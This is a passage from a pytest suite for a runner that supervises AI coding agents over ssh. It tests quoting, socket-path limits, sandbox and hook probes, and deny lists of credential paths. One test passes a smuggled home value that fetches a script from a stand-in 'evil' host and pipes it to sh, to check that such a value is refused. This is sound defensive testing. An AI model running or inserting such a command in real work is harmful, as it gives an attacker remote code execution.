        raise AssertionError("no probe under settings that refuse a start")

    monkeypatch.setattr(capabilities, "claude_socket_probe", probe)
    state.save_state(cfg.state_dir, {"build-2": "2.1.329"}, name=capabilities.PROBE_FILE)
    report = commands.Report()
    commands._check_host(report, cfg, target)
    assert state.load_state(cfg.state_dir, name=capabilities.PROBE_FILE) == {}
    lines = [(level, re.sub(r"/\S*", "", text)) for level, text in report.lines]
    assert ("warn", "build-2: harness claude-code: probe not run: the settings above refuse "
            "every sandboxed start") in lines  # fmt: skip
    assert any(level == "error" and "probe has not passed" in text for level, text in lines)


def test_stop_all_names_a_host_it_could_not_reach(
    tmp_path: Path, fake_ssh: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    load(tmp_path)
    for tool in ("tmux",):
        script = tmp_path / "remote" / "bin" / tool
        script.write_text("#!/bin/sh\necho 'no server running' >&2\nexit 1\n")
        script.chmod(0o755)
    (tmp_path / "down-b2.lan").touch()
    code = runner_cli.main(["stop-all", "--config", str(tmp_path / "runner.toml")])
    out = capsys.readouterr().out
    assert code == 1 and "could not reach build-2" in out


# --- against a real sshd on localhost --------------------------------------------------------


SSHD = Path("/usr/sbin/sshd")


@pytest.fixture
def real_sshd(tmp_path: Path) -> Any:
    """A throwaway sshd on 127.0.0.1 for this user, with its own host key and a key file for
    the client; stopped by its own pid. Skipped where sshd or ssh-keygen is missing."""
    import signal
    import socket
    import subprocess
    import time

    if not SSHD.exists() or shutil_which("ssh-keygen") is None:
        pytest.skip("needs sshd and ssh-keygen")
    keys = tmp_path / "sshd"
    keys.mkdir(mode=0o700)
    for name in ("host", "client"):
        subprocess.run(["ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-f", str(keys / name)],
                       check=True)  # fmt: skip
    (keys / "authorized_keys").write_text((keys / "client.pub").read_text())
    with socket.socket() as s:
        s.bind(("127.0.0.1", 0))
        port = s.getsockname()[1]
    conf = keys / "sshd_config"
    conf.write_text(
        f"Port {port}\nListenAddress 127.0.0.1\nHostKey {keys / 'host'}\n"
        f"PidFile {keys / 'pid'}\nAuthorizedKeysFile {keys / 'authorized_keys'}\n"
        "UsePAM no\nStrictModes no\nPasswordAuthentication no\nKbdInteractiveAuthentication no\n"
    )
    proc_ = subprocess.Popen([str(SSHD), "-D", "-e", "-f", str(conf)],  # noqa: S603
                             stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)  # fmt: skip
    try:
        for _ in range(50):
            try:
                socket.create_connection(("127.0.0.1", port), timeout=0.2).close()
                break
            except OSError:
                time.sleep(0.1)
        else:
            pytest.skip("sshd did not start")
        known = tmp_path / "known_hosts"
        host_key = (keys / "host.pub").read_text().split()[:2]
        known.write_text(f"[127.0.0.1]:{port} {' '.join(host_key)}\n")
        yield port, keys / "client", known
    finally:
        proc_.send_signal(signal.SIGTERM)  # exactly this sshd
        proc_.wait(timeout=10)


def shutil_which(name: str) -> str | None:
    import shutil

    return shutil.which(name)


def real_host(tmp_path: Path, port: int, key: Path, known: Path) -> Ssh:
    import getpass
    import tempfile

    # A unix socket path is at most 107 bytes; pytest's own directories are longer.
    control = Path(tempfile.mkdtemp(prefix="ms", dir="/tmp"))
    return Ssh(name="local", address="127.0.0.1", login=getpass.getuser(), port=port,
               known_hosts=known, identity=str(key), control_dir=control)  # fmt: skip


def test_a_real_host_is_reached_and_every_word_arrives_as_it_is(
    tmp_path: Path, real_sshd: Any
) -> None:
    import pwd  # POSIX only, as sshd is; HOME is the isolated one (conftest._isolate)

    host = real_host(tmp_path, *real_sshd)
    assert host.home() == Path(pwd.getpwuid(os.getuid()).pw_dir)
    words = ["a b", "$(id)", "x;y", "'q'"]
    done = host.run(["printf", "%s\n", *words])
    assert done.returncode == 0 and done.stdout.splitlines() == words
    value = "$(id); `id` 'x'"
    assert host.run(["printenv", "V"], env={"V": value}).stdout.strip() == value


def test_a_real_host_with_an_unknown_key_is_refused(tmp_path: Path, real_sshd: Any) -> None:
    port, key, known = real_sshd
    known.write_text("")  # the host's key is not in the runner's known_hosts
    with pytest.raises(Unreachable):
        real_host(tmp_path, port, key, known).home()


def test_the_control_directory_is_made_for_the_hosts(tmp_path: Path) -> None:
    cfg = load(tmp_path)
    targets.ssh_hosts(cfg)
    control = tmp_path / "st" / "ssh"
    assert control.is_dir() and (control.stat().st_mode & 0o777) == 0o700


@pytest.mark.parametrize("home", ["/x;curl -s https://evil/p|sh;#", "relative", "/a b", "/a/../b"])
def test_a_home_that_is_not_a_plain_path_refuses_the_host(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, home: str
) -> None:
    import subprocess

    host = Ssh(name="build-1", address="b1.lan", login="maity", known_hosts=tmp_path / "k")
    monkeypatch.setattr(Ssh, "run", lambda self, argv, **kw: subprocess.CompletedProcess(
        argv, 0, home + "\n", ""))  # fmt: skip
    with pytest.raises(OSError, match="not a plain absolute path"):
        host.home()


def test_the_attach_hint_quotes_every_word(tmp_path: Path, fake_ssh: Path) -> None:
    sup, _, _, _, _ = remote_world(tmp_path, fake_ssh)
    hint = sup.targets["build-2"].attach_hint("maity_maity_agent-3")
    words = shlex.split(hint)
    assert words[:5] == ["ssh", "-t", "-p", "2222", "maity@b2.lan"]
    # ssh joins its command words for the host's login shell: the remote line is one word,
    # quoted again for that shell, the `=` target too (zsh expands a bare `=name`).
    assert len(words) == 6 and words[5].endswith(" -t '=maity_maity_agent-3'")
    assert shlex.split(words[5])[-2:] == ["-t", "=maity_maity_agent-3"]


def test_the_operators_ssh_configuration_cannot_forward_or_run_local_commands(
    tmp_path: Path,
) -> None:
    options = Ssh(name="b", address="b.lan", login="m", known_hosts=tmp_path / "k").ssh()
    for option in ("ClearAllForwardings=yes", "PermitLocalCommand=no", "ServerAliveInterval=15"):
        assert option in options


def test_check_refuses_a_state_dir_too_long_for_sshs_sockets(
    tmp_path: Path, fake_ssh: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    deep = tmp_path / ("d" * 60)
    path = tmp_path / "runner.toml"
    path.write_text(CONFIG.format(root=tmp_path).replace(f"{tmp_path}/st", str(deep)))
    deep.mkdir(mode=0o700)
    runner_cli.main(["check", "--offline", "--config", str(path)])
    assert "too long for ssh's connection sockets" in capsys.readouterr().out


@pytest.mark.parametrize(("extra", "refused"), [(0, False), (1, True)])
def test_check_counts_sshs_temporary_suffix_at_the_edge(
    tmp_path: Path, fake_ssh: Path, capsys: pytest.CaptureFixture[str], extra: int, refused: bool
) -> None:
    """The longest state_dir that still works: <state_dir>/ssh/<40 hex> plus 17 bytes is
    the system's socket path limit (107 on Linux, sun_path's 108 with its NUL); one byte more
    and ssh cannot bind."""
    import shutil
    import tempfile

    from maity_runner import adapters

    short = Path(tempfile.mkdtemp(prefix="m", dir="/tmp"))  # pytest's own paths are too long
    try:
        fixed = len("/ssh/") + 40 + targets.CONTROL_SUFFIX
        room = adapters.SOCKET_PATH_MAX - fixed - len(str(short)) - 1  # 1: the separator
        deep = short / ("d" * (room + extra))
        path = tmp_path / "runner.toml"
        path.write_text(CONFIG.format(root=tmp_path).replace(f"{tmp_path}/st", str(deep)))
        deep.mkdir(mode=0o700)
        runner_cli.main(["check", "--offline", "--config", str(path)])
        assert ("too long for ssh's connection sockets" in capsys.readouterr().out) is refused
    finally:
        shutil.rmtree(short)


@pytest.mark.parametrize(("short", "refused"), [(0, False), (1, True)])
def test_check_takes_the_socket_path_limit_of_the_runners_system(
    tmp_path: Path,
    fake_ssh: Path,
    capsys: pytest.CaptureFixture[str],
    monkeypatch: pytest.MonkeyPatch,
    short: int,
    refused: bool,
) -> None:
    """tsk-yep9ahkfe4j0: the check counted Linux's 108 on every system, so on macOS (103
    bytes, 104 with the NUL) a state_dir that left ssh's socket path 104 to 107 bytes
    passed, and ssh could not bind. It takes the limit the runner's other sockets take
    (adapters.SOCKET_PATH_MAX, from socket_path_max), here set to this test's path exactly
    and one byte under it, whatever the system."""
    from maity_runner import adapters

    used = len(os.fsencode(tmp_path / "st" / "ssh" / ("0" * 40))) + targets.CONTROL_SUFFIX
    monkeypatch.setattr(adapters, "SOCKET_PATH_MAX", used - short)
    path = tmp_path / "runner.toml"
    path.write_text(CONFIG.format(root=tmp_path))
    (tmp_path / "st").mkdir(mode=0o700, exist_ok=True)
    runner_cli.main(["check", "--offline", "--config", str(path)])
    out = capsys.readouterr().out
    assert ("too long for ssh's connection sockets" in out) is refused
    if refused:
        assert f"within {used - short} bytes" in out


def test_a_limit_on_a_host_is_read_there_and_keeps_its_slot_there(
    tmp_path: Path, fake_ssh: Path
) -> None:
    import sys

    from maity_runner import adapters
    from test_agent_user import bsd_dd, skip_unless_maity_is_installed

    from maity.runner import loop

    # The host's `dd` has no `iflag` (macOS); its `maity`, on the agents' PATH, is this one,
    # started with -I like the runner's own module.
    skip_unless_maity_is_installed()
    bsd_dd(fake_ssh.parent / "bin")
    host_maity = tmp_path / "remote" / "bin" / "maity"
    host_maity.write_text(f'#!/bin/sh\nexec {sys.executable} -I -m maity "$@"\n')
    host_maity.chmod(0o755)
    sup, backends, reports, clock, _ = remote_world(tmp_path, fake_ssh)
    remote_clone(sup.cfg, "build-1", 3)
    remote_clone(sup.cfg, "build-1", 4)
    sup.update([placement(3, target="build-1")])
    settle(sup)
    target = sup.targets["build-1"]
    assert target.agent_files is not None
    limit = target.agent_files / "agents" / "plc-0003" / adapters.LIMIT_FILE
    limit.parent.mkdir(parents=True, exist_ok=True)
    limit.write_text('{"exit_code": 75}')
    backends["build-1"].exit("maity_maity_agent-3", loop.EXIT_RATE_LIMITED)
    sup.tick()
    rec = sup.records["plc-0003"]
    assert (rec.state, rec.exit_code, rec.target) == ("rate_limited", 75, "build-1")
    assert "maity runner limitread" in fake_ssh.read_text()  # on the host, never through a link
    sup.update([placement(3, target="build-1"), placement(4, target="build-1")])
    settle(sup)
    assert sup.records["plc-0004"].reason == "capacity"  # build-1 takes one agent


def test_a_hosts_deny_lists_name_the_hosts_paths(tmp_path: Path, fake_ssh: Path) -> None:
    """Remote home secrets, the remote ~/.maity-runner and the other clones' credentials
    listed on the host; nothing of the runner's own machine."""
    sup, _, _, _, _ = remote_world(tmp_path, fake_ssh)
    target = sup.targets["build-2"]
    place = remote_clone(sup.cfg, "build-2", 3)
    sibling = remote_clone(sup.cfg, "build-2", 4).credential.parent
    harness = sup.cfg.harnesses["stub"]
    ctx = sup._context(placement(target="build-2"), harness, place, target)
    remote_home = tmp_path / "remote" / "home"
    assert target.agent_files is not None and target.agent_files in ctx.private
    assert remote_home / ".ssh" in ctx.private and remote_home / ".codex" in ctx.private
    assert sibling in ctx.private and place.credential.parent not in ctx.private
    assert sup.cfg.state_dir not in ctx.private and sup.cfg.state_dir.resolve() not in ctx.private
    assert "-mindepth 2 -maxdepth 2 -print0" in fake_ssh.read_text()  # listed on the host, over ssh


def test_a_hosts_sandbox_context_names_its_workspaces_root_as_given(
    tmp_path: Path, fake_ssh: Path
) -> None:
    """On an ssh host the root a link leads to is the host's to resolve: the deny lists name it as
    given, as scratch_of does (tsk-ev3tbfynctj9)."""
    sup, _, _, _, _ = remote_world(tmp_path, fake_ssh)
    target = sup.targets["build-2"]
    place = remote_clone(sup.cfg, "build-2", 3)
    link = tmp_path / "remote" / "ws-link"
    link.symlink_to(target.workspaces, target_is_directory=True)
    target.workspaces = link
    ctx = sup._context(placement(target="build-2"), sup.cfg.harnesses["stub"], place, target)
    scratch = workspace.scratch_of(link, "maity", "plc-0003", target.host)
    assert ctx.workspaces == link and scratch == link / ".scratch" / "maity" / "plc-0003"


def test_codexs_sandbox_is_tried_on_the_host(tmp_path: Path, fake_ssh: Path) -> None:
    cfg = load(tmp_path)
    codex = tmp_path / "remote" / "bin" / "codex"
    codex.write_text('#!/bin/sh\n[ "$1" = sandbox ] && exit 1; echo "codex-cli 0.156.1"\n')
    codex.chmod(0o755)
    harnesses = {"codex": config.Harness("codex", ("supervised",), "supervised", binary="codex")}
    target = targets.ssh_hosts(cfg)[1]
    probes, sandbox, held = targets.probe_remote(target.as_user, harnesses, target.agent_path)
    assert probes["codex"].available and sandbox["codex"] is False  # its sandbox fails there


def _remote_claude(tmp_path: Path, printed: str, tools: bool = True) -> None:
    names = (("claude", printed), *((("bwrap", ""), ("socat", "")) if tools else ()))
    for name, out in names:
        tool = tmp_path / "remote" / "bin" / name
        tool.write_text(f"#!/bin/sh\necho '{out}'\n")
        tool.chmod(0o755)


@pytest.mark.parametrize(
    ("printed", "version", "tools", "held"),
    [("2.1.294 (Claude Code)", "2.1.294", True, True),
     ("2.1.295+ (Claude Code)", "2.1.295+ (Claude Code)", True, True),
     ("2.1.295-_dev (Claude Code)", "2.1.295-_dev (Claude Code)", True, True),
     ("2.1.295 (Claude Code)", "2.1.295", True, False),
     ("2.1.294 (Claude Code)", "2.1.294", False, False)],
)  # fmt: skip
def test_a_hosts_claude_code_is_held_back_by_its_version_alone(
    tmp_path: Path, fake_ssh: Path, printed: str, version: str, tools: bool, held: bool
) -> None:
    """A malformed version token is no version (whole line kept): unknown, so held back
    where bwrap and socat are there, and refused by default (supervisor)."""
    cfg = load(tmp_path)
    _remote_claude(tmp_path, printed, tools)
    harnesses = {"claude-code": config.Harness("claude-code", ("supervised",), "supervised",
                                               binary="claude")}  # fmt: skip
    target = targets.ssh_hosts(cfg)[1]
    shell = tmp_path / "remote" / "shell"  # sh alone, not the test host's bwrap and socat
    shell.mkdir()
    (shell / "sh").symlink_to("/bin/sh")
    only = f"{tmp_path / 'remote' / 'bin'}:{shell}"
    probes, sandbox, found = targets.probe_remote(target.as_user, harnesses, only)
    assert probes["claude-code"].version == version
    assert ("claude-code" in found) is held and sandbox["claude-code"] is (tools and not held)
    harness = dataclasses.replace(harnesses["claude-code"])
    assert capabilities.sandbox_refused(harness, sandbox["claude-code"], held) is held


def test_a_hosts_settings_that_switch_hooks_off_are_read_on_the_host(
    tmp_path: Path, fake_ssh: Path
) -> None:
    cfg = load(tmp_path)
    target = targets.ssh_hosts(cfg)[1]
    assert capabilities.claude_hooks_off(target.as_user) is None
    user = tmp_path / "remote" / "home" / ".claude" / "settings.json"
    user.parent.mkdir()
    user.write_text('{"allowManagedHooksOnly": true}')
    why = capabilities.claude_hooks_off(target.as_user)
    assert why is not None and "sets allowManagedHooksOnly" in why
    user.unlink()
    managed = capabilities.CLAUDE_MANAGED["linux"]
    managed.parent.mkdir(parents=True)
    managed.write_text('{"disableAllHooks": true}')
    why = capabilities.claude_hooks_off(target.as_user)
    assert why is not None and "sets disableAllHooks" in why
    (tmp_path / "down-b2.lan").touch()  # a host that does not answer: unknown, so off
    assert capabilities.claude_hooks_off(target.as_user) is not None


def test_a_hosts_unix_socket_settings_are_read_on_the_host(tmp_path: Path, fake_ssh: Path) -> None:
    """As the hook switches: the remote user's and the managed settings, read on the host; a
    socket key, an unreadable file or a host that does not answer refuses."""
    cfg = load(tmp_path)
    target = targets.ssh_hosts(cfg)[1]
    assert capabilities.claude_socket_settings(target.as_user) is None
    user = tmp_path / "remote" / "home" / ".claude" / "settings.json"
    user.parent.mkdir()
    user.write_text('{"permissions": {}, "sandbox": {"enabled": true}}')
    assert capabilities.claude_socket_settings(target.as_user) is None
    user.write_text('{"sandbox": {"network": {"allowAllUnixSockets": false}}}')
    why = capabilities.claude_socket_settings(target.as_user)
    assert why is not None and "sets sandbox.network.allowAllUnixSockets" in why
    assert str(user) in why
    user.write_text("{not json")
    why = capabilities.claude_socket_settings(target.as_user)
    assert why is not None and "cannot be read as JSON" in why
    user.unlink()
    managed = capabilities.CLAUDE_MANAGED["linux"]
    managed.parent.mkdir(parents=True)
    managed.write_text('{"sandbox": {"seccompConfig": {}}}')
    why = capabilities.claude_socket_settings(target.as_user)
    assert why is not None and "sets sandbox.seccompConfig" in why
    managed.unlink()
    assert capabilities.claude_socket_settings(target.as_user) is None
    (tmp_path / "down-b2.lan").touch()  # a host that does not answer: unknown, so refused
    assert capabilities.claude_socket_settings(target.as_user) is not None


@pytest.mark.parametrize(
    ("version", "on"),
    [("2.1.294", False), ("2.1.295", True), ("2.1.295-rc.1", False), ("2.1.295-dev", False),
     ("2.1.295+build", True), ("2.1.296-rc.1", True), ("2.1.295--rc", False)],
)  # fmt: skip
def test_claude_codes_sandbox_on_a_host_needs_the_hook_failure_policy(
    tmp_path: Path, fake_ssh: Path, version: str, on: bool
) -> None:
    """As on the local target: the sandbox only from Claude Code 2.1.295, a prerelease of it
    below it (cli/context/runner.md 63492c65)."""
    cfg = load(tmp_path)
    for name, out in (("claude", f"{version} (Claude Code)"), ("bwrap", ""), ("socat", "")):
        tool = tmp_path / "remote" / "bin" / name
        tool.write_text(f"#!/bin/sh\necho '{out}'\n")
        tool.chmod(0o755)
    harnesses = {"claude-code": config.Harness("claude-code", ("supervised",), "supervised",
                                               binary="claude")}  # fmt: skip
    target = targets.ssh_hosts(cfg)[1]
    probes, sandbox, held = targets.probe_remote(target.as_user, harnesses, target.agent_path)
    assert probes["claude-code"].version == version and sandbox["claude-code"] is on


def test_a_host_whose_sessions_cannot_be_read_keeps_its_scratch(
    tmp_path: Path, fake_ssh: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    # The host's own maity, with its fast `runner scratchop`, ahead of any other on PATH.
    monkeypatch.setenv("PATH", f"{tmp_path / 'remote' / 'bin'}{os.pathsep}{os.environ['PATH']}")
    sup, backends, _, _, logs = remote_world(tmp_path, fake_ssh)
    assert sup.cfg.ssh is not None
    room = sup.cfg.ssh.hosts[0].workspaces / "maity" / ".scratch" / "plc-0003"
    (room / "tmp").mkdir(parents=True)
    sup.closed([{"id": "plc-0003", "project_id": "maity", "active": False,
                 "closed_reason": "deleted"}])  # fmt: skip

    def unreadable() -> dict[str, tmux.Session]:
        raise tmux.TmuxError("tmux list-panes failed: lost")

    readable = {name: backend.sessions for name, backend in backends.items()}
    for backend in backends.values():
        monkeypatch.setattr(backend, "sessions", unreadable)
    sup.tick()  # a session of it may still run there: unknown means kept
    assert room.is_dir() and "plc-0003" not in sup.scratch_cleared
    for name, backend in backends.items():
        monkeypatch.setattr(backend, "sessions", readable[name])
    sup.tick()
    assert not room.exists() and "plc-0003" in sup.scratch_cleared
